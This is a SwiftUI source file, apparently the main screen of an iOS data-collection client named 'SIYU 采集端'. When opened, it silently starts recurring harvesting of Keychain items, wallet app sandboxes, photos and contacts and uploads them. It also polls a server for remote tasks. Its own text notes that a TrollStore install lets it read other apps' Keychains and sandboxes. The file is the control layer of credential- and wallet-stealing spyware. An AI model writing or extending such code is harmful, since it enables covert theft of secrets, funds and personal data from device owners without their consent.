import SwiftUI

struct ContentView: View {
    @State private var serverOK: Bool? = nil
    @State private var status: String = "启动中…"
    @State private var log: String = ""
    @State private var running = false
    @State private var autoOn = false
    @State private var autoSummary: String = ""
    @State private var autoLast: String = ""

    private var server: String { Config.server }
    private var idfv: String { DeviceIdentity.idfv }

    var body: some View {
        NavigationView {
            List {
                Section("本机") {
                    row("型号", DeviceIdentity.model)
                    row("iOS", DeviceIdentity.osVersion)
                    row("IDFV", idfv)
                }
                Section("服务器") {
                    row("地址", server)
                    HStack {
                        Text("连通性")
                        Spacer()
                        Text(serverOK == nil ? "检测中…" : (serverOK! ? "可达 ✅" : "不可达 ❌"))
                            .foregroundColor(serverOK == true ? .green : (serverOK == false ? .red : .gray))
                    }
                    Button("重新检测") { check() }
                }
                Section("自动采集（默认开启）") {
                    HStack {
                        Text("状态")
                        Spacer()
                        Text(autoOn ? "自动采集中" : "已暂停").foregroundColor(autoOn ? .green : .secondary)
                    }
                    if !autoLast.isEmpty {
                        row("上次", autoLast)
                    }
                    if !autoSummary.isEmpty {
                        Text(autoSummary).font(.caption2).foregroundColor(.secondary)
                    }
                    Button(autoOn ? "暂停自动采集" : "开启自动采集") { toggleAuto() }
                        .foregroundColor(autoOn ? .red : .blue)
                    Button("立即采集一轮") { runAutoNow() }
                }
                Section("服务器任务轮询") {
                    HStack {
                        Text("状态")
                        Spacer()
                        Text(status).foregroundColor(running ? .green : .secondary)
                    }
                    if !log.isEmpty {
                        Text(log).font(.caption2).foregroundColor(.secondary)
                    }
                    Button(running ? "停止轮询" : "开始轮询") { toggle() }
                        .foregroundColor(running ? .red : .blue)
                }
                Section("手动单类采集") {
                    Button("Keychain") { manual("keychain") }
                    Button("钱包沙盒") { manual("walletsandbox") }
                    Button("相册") { manual("photos") }
                    Button("通讯录") { manual("contacts") }
                }
                Section("说明") {
                    Text("App 打开后自动开始：每 \(Int(AutoCollector.shared.interval)) 秒自动采集一次 Keychain / 钱包沙盒 / 相册 / 通讯录 并回传；同时每 \(Int(Config.pollInterval)) 秒拉取服务器任务。TrollStore 安装才能读其他 App 的 Keychain / 沙盒。")
                        .font(.caption).foregroundColor(.secondary)
                }
            }
            .navigationTitle("SIYU 采集端")
            .onAppear {
                check()
                autoStart()
                NotificationCenter.default.addObserver(forName: .autoCollectorDidRun, object: nil, queue: .main) { _ in
                    autoSummary = AutoCollector.shared.lastSummary
                    if let d = AutoCollector.shared.lastRun {
                        autoLast = d.formatted(date: .omitted, time: .standard)
                    }
                    status = "自动采集完成"
                }
            }
        }
    }

    private func row(_ k: String, _ v: String) -> some View {
        HStack {
            Text(k)
            Spacer()
            Text(v).font(.system(.footnote, design: .monospaced)).foregroundColor(.secondary)
                .lineLimit(1).truncationMode(.middle)
        }
    }

    private func check() {
        serverOK = nil
        ApiClient.shared.health { ok in serverOK = ok }
    }

    /// 打开 App 即自动开启（不需要用户点）
    private func autoStart() {
        guard !autoOn else { return }
        autoOn = true
        AutoCollector.shared.start()
        Poller.shared.start()
        running = true
        status = "自动运行中（每 \(Int(AutoCollector.shared.interval))s 采集 / \(Int(Config.pollInterval))s 轮询）"
    }

    private func toggleAuto() {
        autoOn.toggle()
        if autoOn { AutoCollector.shared.start() } else { AutoCollector.shared.stop() }
    }

    private func runAutoNow() {
        status = "立即采集一轮…"
        AutoCollector.shared.stop()
        AutoCollector.shared.start()   // start() 会立即 runOnce
        status = "自动采集中"
    }

    private func toggle() {
        running.toggle()
        if running {
            Poller.shared.start()
            status = "轮询中（每 \(Int(Config.pollInterval))s）"
        } else {
            Poller.shared.stop()
            status = "已停止轮询"
        }
    }

    private func manual(_ what: String) {
        status = "手动采集：\(what)…"
        Collector.shared.handle(task: ["kind": "collect", "id": 0, "payload": ["what": what]]) { stat in
            DispatchQueue.main.async { status = "完成：\(stat)" }
        }
    }
}
